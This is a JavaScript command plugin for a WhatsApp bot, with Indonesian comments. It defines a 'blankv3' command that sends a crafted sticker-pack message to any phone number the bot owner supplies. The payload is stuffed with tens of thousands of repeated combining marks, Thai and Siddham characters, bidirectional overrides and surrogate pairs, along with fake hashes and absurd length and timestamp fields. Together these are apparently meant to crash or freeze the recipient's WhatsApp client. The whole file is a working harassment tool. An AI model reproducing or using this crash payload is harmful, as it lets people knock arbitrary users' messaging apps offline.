import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== PAYLOAD ENGINE =====
async function SoVanderV6(sock, target) {
  var _crypto = await import('node:crypto');
  var crypto = _crypto.default || _crypto;
  var messageId = crypto.randomBytes(16).toString('hex').toUpperCase();

  // PENTING: Semua \\u di-escape biar dibaca sebagai literal string
  var diac = "a\\u0300\\u0301\\u0302\\u0303\\u0304\\u0305\\u0306\\u0307\\u0308\\u0309".repeat(8000);
  var thai = "\\u0e40".repeat(100000);
  var java = "ꦾ".repeat(70000);
  var bidi = "\\u202E\\u202D".repeat(20000);
  
  // Gw ubah jadi unicode escape biar aman dari error file encoding
  var sidd = "\\u{111C2}\\u{111B5}\\u{111B4}\\u{111BF}".repeat(8000); 
  var surr = "\\uD800\\uDC00\\uD801\\uDC01".repeat(15000);

  var payload = {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",

      name: "\\u202E" + sidd + bidi,
      publisher: surr + "\\u202E".repeat(8000),

      stickers: [
        {
          fileName: "sticker_1.webp",
          isAnimated: false,
          emojis: ["😎", "🔥", "💀"],
          accessibilityLabel: "S" + diac,
          isLottie: false,
          mimetype: "image/webp",
          premium: 0
        },
        {
          fileName: "sticker_2.webp",
          isAnimated: false,
          emojis: ["😈", "⚠️"],
          accessibilityLabel: "S" + thai.substring(0, 30000),
          isLottie: false,
          mimetype: "image/webp",
          premium: 0
        },
        {
          fileName: "sticker_3.webp",
          isAnimated: false,
          emojis: ["💥"],
          accessibilityLabel: "S" + sidd + surr.substring(0, 10000),
          isLottie: false,
          mimetype: "image/webp",
          premium: 0
        }
      ],

      fileLength: "99999999999999",
      // Pakai Uint8Array biar Baileys gak rewel
      fileSha256: new Uint8Array(32).fill(0xff),
      fileEncSha256: new Uint8Array(32).fill(0x00),
      mediaKey: new Uint8Array(32).fill(0xaa),
      
      // BUANG \u0000 dari sini biar gak ngerusak protobuf
      directPath: "/v/t62.15575-24/null.enc",

      caption: thai,
      packDescription: java + sidd,

      contextInfo: {
        forwardingScore: 9999,
        isForwarded: true,
        quotedMessage: {
          conversation: bidi + sidd + thai.substring(0, 20000)
        }
      },

      mediaKeyTimestamp: "-1"
    }
  };

  try {
    await sock.relayMessage(target, payload, { messageId: messageId });
    console.log("[BlankV3] Payload Sent to " + target);
  } catch (err) {
    console.error("[BlankV3] Error:", err.message);
  }
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {
case 'blankv3': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }

  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 628123456789');
    return true;
  }

  var jidx = String(q).replace(/[^0-9]/g, "");
  if (jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !! (Ganti 0 jadi 62)');
    return true;
  }

  var target = jidx + '@s.whatsapp.net';
  
  await Reply('success! send BlankV3 to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');
  
  await SoVanderV6(conn, target);

  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:blankv3',
  commands: ['blankv3'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});